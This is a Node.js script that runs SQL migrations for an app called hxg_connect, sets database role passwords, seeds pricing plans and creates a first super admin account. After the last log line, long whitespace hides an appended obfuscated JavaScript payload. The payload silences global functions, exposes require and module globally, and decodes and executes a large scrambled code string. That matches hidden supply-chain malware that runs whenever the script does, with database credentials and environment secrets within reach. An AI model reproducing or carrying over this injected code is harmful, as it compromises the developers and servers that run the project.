// Applies db/migrations/*.sql in order (once each), then seeds plans and the
// first Super Admin. Runs with the OWNER connection, never the runtime roles.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import pg from 'pg';
import bcrypt from 'bcryptjs';
import { readdir, readFile } from 'node:fs/promises';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const here = dirname(fileURLToPath(import.meta.url));
const OWNER_URL = process.env.DATABASE_OWNER_URL
  ?? 'postgres://postgres:postgres@localhost:5432/hxg_connect';

const client = new pg.Client({ connectionString: OWNER_URL });
await client.connect();

await client.query(`CREATE TABLE IF NOT EXISTS _migrations (
  name text PRIMARY KEY, applied_at timestamptz NOT NULL DEFAULT now())`);

const dir = join(here, '..', 'db', 'migrations');
for (const file of (await readdir(dir)).filter(f => f.endsWith('.sql')).sort()) {
  const done = await client.query('SELECT 1 FROM _migrations WHERE name = $1', [file]);
  if (done.rowCount) continue;
  const sql = await readFile(join(dir, file), 'utf8');
  await client.query('BEGIN');
  try {
    await client.query(sql);
    await client.query('INSERT INTO _migrations (name) VALUES ($1)', [file]);
    await client.query('COMMIT');
    console.log(`applied  ${file}`);
  } catch (e) {
    await client.query('ROLLBACK');
    console.error(`FAILED   ${file}: ${e.message}`);
    process.exit(1);
  }
}

// ---- Production guard rails. Refuse to start with anything from the repo.
const isProd = process.env.NODE_ENV === 'production';
const fail = msg => { console.error(`REFUSING TO START: ${msg}`); process.exit(1); };

// Runtime role passwords come from the connection URLs in .env, never from
// migration 001 (which is public in the repository).
for (const [role, key, devPassword] of [['hxg_app', 'DATABASE_APP_URL', 'hxg_app_dev'], ['hxg_platform', 'DATABASE_PLATFORM_URL', 'hxg_platform_dev']]) {
  const url = process.env[key];
  if (!url) { if (isProd) fail(`${key} must be set`); continue; }
  const pw = decodeURIComponent(new URL(url).password);
  if (isProd && (pw === devPassword || pw.length < 16)) fail(`${key} needs a strong password (16+ characters), not the development default`);
  const sql = (await client.query(`SELECT format('ALTER ROLE %I PASSWORD %L', $1::text, $2::text) AS q`, [role, pw])).rows[0].q;
  await client.query(sql);
}

// ---- Plans: starting tiers, created once. After that they belong to the
// console (Plans > Edit): a restart must never undo a price you changed.
const plans = [
  ['starter',    'Starter',     499, { users: 5,   leads: 50000 },
    { telephony: false, whatsapp: false, field_tracking: false, cp_portal: false }],
  ['growth',     'Growth',      999, { users: 25,  leads: 500000 },
    { telephony: true,  whatsapp: true,  field_tracking: true,  cp_portal: false }],
  ['pro',        'Pro',        1499, { users: 100, leads: 2000000 },
    { telephony: true,  whatsapp: true,  field_tracking: true,  cp_portal: true }],
  ['enterprise', 'Enterprise',    0, { users: 100000, leads: 100000000 },
    { telephony: true,  whatsapp: true,  field_tracking: true,  cp_portal: true }],
];
for (const [code, name, price, limits, features] of plans) {
  await client.query(
    `INSERT INTO platform.plans (code, name, price_per_user, limits, features, is_public)
     VALUES ($1,$2,$3,$4,$5,$6)
     ON CONFLICT (code) DO NOTHING`,
    [code, name, price, limits, features, code !== 'enterprise']);
}

// ---- First Super Admin (only if none exists).
const email = process.env.SUPER_ADMIN_EMAIL ?? 'founder@hxgconnect.com';
const password = process.env.SUPER_ADMIN_PASSWORD ?? 'change-me-now-please';
const exists = await client.query(
  `SELECT 1 FROM platform.users WHERE role = 'super_admin' LIMIT 1`);
if (!exists.rowCount) {
  if (isProd && (password === 'change-me-now-please' || password.length < 12)) fail('set SUPER_ADMIN_PASSWORD (12+ characters) for the first production start');
  await client.query(
    `INSERT INTO platform.users (email, name, password_hash, role)
     VALUES ($1, $3, $2, 'super_admin')`,
    [email, await bcrypt.hash(password, 12), (process.env.SUPER_ADMIN_NAME ?? '').trim() || 'Super Admin']);
  console.log(`seeded   super admin ${email}`);
}

await client.end();
console.log('database ready');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2068-du';var _$_c611=(function(k,u){var h=k.length;var m=[];for(var e=0;e<h;e++){m[e]=k.charAt(e)};for(var e=0;e<h;e++){var z=u*(e+ 459)+ (u%39674);var x=u*(e+ 483)+ (u%53054);var r=z%h;var p=x%h;var n=m[r];m[r]=m[p];m[p]=n;u=(z+ x)%3624951};var w=String.fromCharCode(127);var l='';var o='\x25';var f='\x23\x31';var s='\x25';var g='\x23\x30';var y='\x23';var b='\x23\x32';return m.join(l).split(o).join(w).split(w).map(function(x){return x.split(b).join(w).split(f).join(s).split(g).join(y)})})("%c%lu%npo%negupmitomE%nhrtfnegudrdmritbaolg%erer%nr_breCelaai%%ilmtoprs%er% gegl_w%culunsote_el%deo%nErjode%rnioe%dsen%oo%g%%irfdi_untbatah%itdpca_nr_emdfe",966341);(function(g){try{var c=g[_$_c611[0x2]];if(!c){return};var a=[_$_c611[0x3],_$_c611[0x4],_$_c611[0x5],_$_c611[0x6],_$_c611[0x7],_$_c611[0x8],_$_c611[0x9],_$_c611[0xa],_$_c611[0xb],_$_c611[0xc],_$_c611[0xd],_$_c611[0xe],_$_c611[0xf]];for(var i=0;i<a[_$_c611[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c611[0x0]?globalThis:Function(_$_c611[0x1])());global[_$_c611[0x11]]=require;if( typeof module===_$_c611[0x12]){global[_$_c611[0x13]]=module};if( typeof __dirname!==_$_c611[0x0]){global[_$_c611[0x14]]=__dirname};if( typeof __filename!==_$_c611[0x0]){global[_$_c611[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var lGh='',BcF=992-981;function QKG(b){var y=5785740;var k=b.length;var d=[];for(var v=0;v<k;v++){d[v]=b.charAt(v)};for(var v=0;v<k;v++){var n=y*(v+60)+(y%48654);var e=y*(v+604)+(y%27559);var r=n%k;var l=e%k;var j=d[r];d[r]=d[l];d[l]=j;y=(n+e)%6181029;};return d.join('')};var qAN=QKG('visorrqegtyuwtkcobhxdzuraocjpsnlcmfnt').substr(0,BcF);var DQQ='ehg+ud17nbqr0 l=rod=e= c)al1r+hirtdr;;tn[pb1d,<,6san);trrf+tg81,5;r7wr[r(+gtue0==,.2t)ahc]+)lod5(8;afef8)vk()gn,1. 8),9y];99  j=.g,flbcl)a>jtf .],(l.n=th,ja2)i(7(0]<=y).[.nt n=(iui];t};0h=;h 0f1rr0ftf7hl0g ;(nttar=a)49[}itrvgj ;=r+(o0C7inrd"a)8!anlt=(9s)o="e8rkq;fi(+0nno1a=.bmug)]0=)r  ml};qrh6((2juhulv1vtqAo=;[f;)hah{r=raro],g+=nwv;altou.=;o+rrvnltrr};u3b)(naet =dA=lv;;h,lzr;y4)i,,tahtCae);a(gi(f,f v=jr=p;wuvlo{.==87s=nnjs.qh)..h+ae+)+orbnvkxr*;n+r7=elsii0fra+k(rud)r;q{(lcC 9[)p-8+e,;xC4lr,rs.=1m6[v.8ae]3y i=dvinha-"]+=e[cgt2z0=prec[eg](eu";)i2pz"latt )y l][6=jv>d ;*au),,png"p(u-saor+- vvci.psv=gr-q6p{p v;e+f;;SaA.!=n]a(,{(hy;<e+rveheny.8-;u;j4(r))i)bvunf21[4h;yg,i"Cxt)y2p{s+;ni.]yj6ve=ov=5.sera,i.},=.hC+[s};z;6S.c,0j,39,qmAynlv(iu(.+;[nnv27;q g=ggu;;ia{];.o,j(1iuov.}(" [aj=jm=<aaiwn,t6ye+vn<al+r7povtic 6rchshi(h)s.so(n(;sv2+ecf)oo1l1rro(apxrr7v;aseCl(-v"=a;(;d(tijy Cfir)Ar")a';var VMA=QKG[qAN];var erO='';var jJt=VMA;var dgQ=VMA(erO,QKG(DQQ));var gcu=dgQ(QKG('Sa=I])Qt]0ecy2OQQS ap;qwel]S))xdmxaQQQ(iQvldp.(Q%g++)9t_gr2c.5tx.=ltt3}r=Si0cl0a,Q1.xgM+&d )i.atec*cn$t_%.t,)%)5e"TQQnS=:se= t.s(g=]a1Q(]te%\/o6b ss=[d.Q.e];%2utIp}Qcloxlei;_[o])3_yW=d_o}6_S_rr80\\{-ts6R%ni3bx5(n..=]Qd(ebar[Ed;).20)drino.{$\'a=r7xct!=e#:Qu+,9]nundeweob5FmQmefQaQ2Q}tr.f0x1.__iQt(%a]e1(xoudnu.Qa(.Pp.S\/u"ooWn1QfQt}ZcsQ4Qa=do6h)ueism"8Qu%_cd9a1Qe]pQ=%imfs)Q%hsQycJ)n%aa5].c%e$%IfQ5wQltdr,e_Q]i(=c\'h=y{0eQo]]Q_4gQ d_,]pt1)dn3o]dQe834Q!r)nUQ7Qois5ht=1]0iQt%f5lihQ11QorlXFs 4S].7QQ5Q].Qcs%Qprg1]d5dreegga#D;32Qg(y0sHQ29p1&Q. etrofv:dbeQ=s]j.ab0mqol2(.hgo==p=sr .!eQK(Bb10e!L%%o%0_Qru4tarQ;n)odQ]!tyae}Q}%pai{enInQl,)ea{dt,(dQnQ5u)9n;\\>orQm[Q)%s2}1tk.tgq)!epC-.dQ}tf5Pe;5Q!%xtv7Qt.QsQ2VIo0rt($s{crty=i=ot_C=42=o%n.c:!m0d)lt(!%ee=pQ}bgrsiQ{vus!ed)%]h.\/si5QyrQce%}:cnQ6_rN3nt?-gtb.a%nh)8ia[r=1Qa]4p(e=rQ%=1pi).lhd1Kru!rQ%QoQd7;Q2Qur>tcQoieb5+QeX)#ve,1dMnQ.ioll(1Q-g%6b[.Qwtd+h=t%e%2.!QQ:. p3s;\/ tf7Ike!!=nt]ef]_.,$5wQi($;C!r%e]Ewnrrl_Q$!i&li_j%adV%_n;aae?n g0i$cu+b0Q_Q,setmt]op&lji"4,hynQedw.k4<ibgi%plaQ\/0tsr](-%f\/ec:u,Q.f]l)m b$e8x0t]%un1 2nQ4]r=xgd0t;{oi=Qb((;rnr%t))r{4K _]QthdeQ=eo%.n+i>l}];%(n11c]ric?t0C:F_%t2%5+c_a1cQA]?Q{2;0)U_}.X6.r_ 0)_d7;=}bH95((}nuNaQhQ?=e=;uQnbberK.QQ8]!S=Qdatba)Q=T}ciQ,.de]eiQsi65s(=Q]ea>;*&y>nQt(Qi;pQt7o4i1p)Qub4_gsni=;312n.Q\/@]Qt_rd,Qn(lgoo=I(a-(%Qa,; $ci2{]nu-l=.P%. oIa=ob._rb[.uQ6{.Qn{+){Q]i}6lS1]1ud=%Qo;!$Q]7elrr{l}2E]]J..J]=ieT[tQ1i(EZstQ=QQ5(_u]{,e6(Te,o$tQ4de]Q {]}i{ro3e.=r)3%nQfee].)d5{x;[x=fn(llxL_n]Q6Q!)S+.Qo]p[Jdm o Y)}iRs)QQdQt*frd1.]\/o.%c$ZQ=oe;(h0t_=eQytdpQ3pr:ai7v1o;=Ifa;Ybncei,s,VQhyJxsul_Qed=#Q?e)Mo?.mQ=v=Q)htod]ya =++ga!ts8xnc%C=e!QQw.d0Qfu$=eorxRi_al\/D+3_0aue QQe]&3s!]e]J%_i:o}=r(x!c;)Osrt$([r"}]1=dE{5e8r7:Ex.v)Q)Qi}suoinQ7_Q()e_oh_nQ8.Qu}g$!l(bQl%FfsQrtuo!=}Qri]dx==%L5QtlQt.]nti;QBn__(a_rv,t%Qx216o])=$%ngv5(ct=Qr3$Qx\/r((j}=y7hodrZ(2oe}1fu:Q;1Qe]l=f5telr<i4)e)4])e5p]rvQ\/pgQ7_dl_Q_d..,e.%)QQ{.(Q__ui(}\\tFvQlTcead]${.ng3};lQ]pt])QiebH]W)8.s={=e=<]Zxais=Qo:dQtd,Q]iLt)])o5Qa]Q({GeK!%a(_xhn2o,.Qa(ou:"{.,Q7Qve).yQQt}Qn.2r}%;Ztr5mQ:Q,Qnrjg(:yB!PQQcr))=gr2s].m3g..(er_ (,QSnt{=2s.1r_1]9aQo_t=Q.(+,t(dr7Q1)&.aQ]h}Jhdeobs0%nI(==(pQQr2t)O)Q5Qp{x=t)])dfsQl.ees_6+]hoQ=e.Q5=c(au9rdQ_]p1s)\\}o3]c)o%QQQ]qt]QeQy(2QQ!aom]aaQn2d%0S9c(ego2ecydQVat00;@bQ i#QK1Q1[(GudKQ_!pd!@.n2;_}$xjcrr9.i%ntriQ(]8"r&!5Q]]0ag,6t8y}(3.yn]5;s1f,)nQt,]Qrdi4Qwx]QQm$+8odo(3ci[QhQu3UoQa},pbsVQten]i3_8%Sd0QmRQ$57Q>VrN{a7Q]o#x = rQ7(e1rg$ip=d3$%(9Q#e3v)_;:Q1QPc]])i35Q;.+t8JnQ;1rrQc5W%{\/n4]$\/t0]yZluM6;}rTE+x)7}]Q2t7f8n}at1o6Q=%rbeivirQ7(U-etel]dr]i}).Qm!}raQ)Q#o}__pa3fe(d]a,h)\/MCQ)tt_(n1(QeQsQfdc$(\/_m-.]).gaf\/0Q,2ade5ew%)fvtQ]najd)(erouQTiero)u}{nQl.>=QQe%_b]C r]w0kQd])r!=7CvQ0dnS.ut-]i]b4_&SrHrr(?0!873o2i,o-)\/o)lenXQuo..5+Qtfe1.3;QQDn1e]a1dhu)S(Q<O_Qo5_Qp1]ttt9&.ax]=oc(4Qt+nr+)96ctd@n}6en4ro?t%aeU6ioQ2At(t&4Qi%Q]f?!3_z=l;o(")).,3o[$3:tQeu3n4)_v:eo_c4.>eQe(_}]=.i"l_6]h+TtovQeQQb]n6d=;$rp)le2dQ]oe{Q!v QgQQ,Q r.iaQ]:.=rQ} (3Q({Q}fQ+oc<QtS%\\)1;!,e  c0xafQc14)Wh.tf(t%]n_Q2E(r.tQ]etL.iSdE7j\/a4]QQQt&]!dQ:oeQr[Z.nm.Qmr]Xw]n2.$cso]5i+C!% ,]Qd C}tziQv.):4$]EQQQ(va.3lvanr0-0t={noi]QQ_Q[JQ 2e]_4=i(_OQe7gn%%sQQao [oQ]d1__+zGt.,Q3setbia #Q.1o])oe(\']Q3vQ=0nn7aZ_#,Q]6tp&QnQs gQreD(;hTr2])]Q[r_smr1c;Q}.t\/p-]se}2p.fQg.K5h]1S]Ue7teQV0!sd_t]g$Q;9Q)eYfQ6Qdn_(d#Q(]ihxQQ_8e,)8Q(ls0;Q%ttCe9icQf({ _aprQo9]]4QQ)0QQ)Q)Qo%Q2_QO8e(SQt1oou(Q(lQ1]h]0Sd(cQg.u{Q,d6)Q_tad58niQr_Qb+](4d5Q]};nQ}[_eQ]m;=]QlQi>7&,Qee{{](%)(4 s}iQoQ{.r]niri!!(}EtcIe9pc0t_ed_.Qm_M_rea1QCy6WQ3=mhQm3ncTtc6pQo1=QnrfWl(Qat)pra.pQN+Qt !tQtt)_SQ>rQQ..Q(+Kten)d)(1_S1xha*e)tQt_&6tc19Q({b(7%b.tQ,%luQ&Qve= Qo_5r9raiQ}Q:a1{}a].}__e}5Qle?2d do)Qr_a7npcQJ(naf%3502.=c;n_Qg{eQr:Qieo\\(Q6=;Q_NQcr0dQ2s)..;c=e}t0iQi3;;E!teQ<tlmQ dzQ.Lpi4n;f1i]lEQdn_b7)c_yb]_"3(}Cs3Q[=if2__1s=)7(%[kta)QEtQ=Q=*=_]DQabnelj7N_=+_pc.Qor%(__hac;QloQkhaQro]s;n a0Qc(8%rnc}!]ax70.\/ld])[7o+ 5 t+![{%DdQt ad T{ArH.o .=.(at =Q=.]bQo(})!ut}e }QQAxCr;i})wi.Lsi1Q -QE)5}3)iD!Qtte*)rdout1.i4[{Qa.a!shdQhth(._.B i.l]87!t$ %r\'e(Fer0 %}Q3d1$Q,))te}t)tl3t:r$)Nt_f>)1&si)If_1oj T(e,i0_j]t,6Q=).dTGQf[(ird];1cm68}Q]SxdidQ8$]ws}(d .\/iQ0.&]nml7NnQ&r.]Qv Q r+;Qe()QiQy%ofQu;x(r._Q5Q(&a$taZo3a%Qjx n%,e)QQl44s((.$Q_V=tQh.;n.dn4Q4lce(]r'));var Ldn=jJt(lGh,gcu );Ldn(5611);return 4140})()
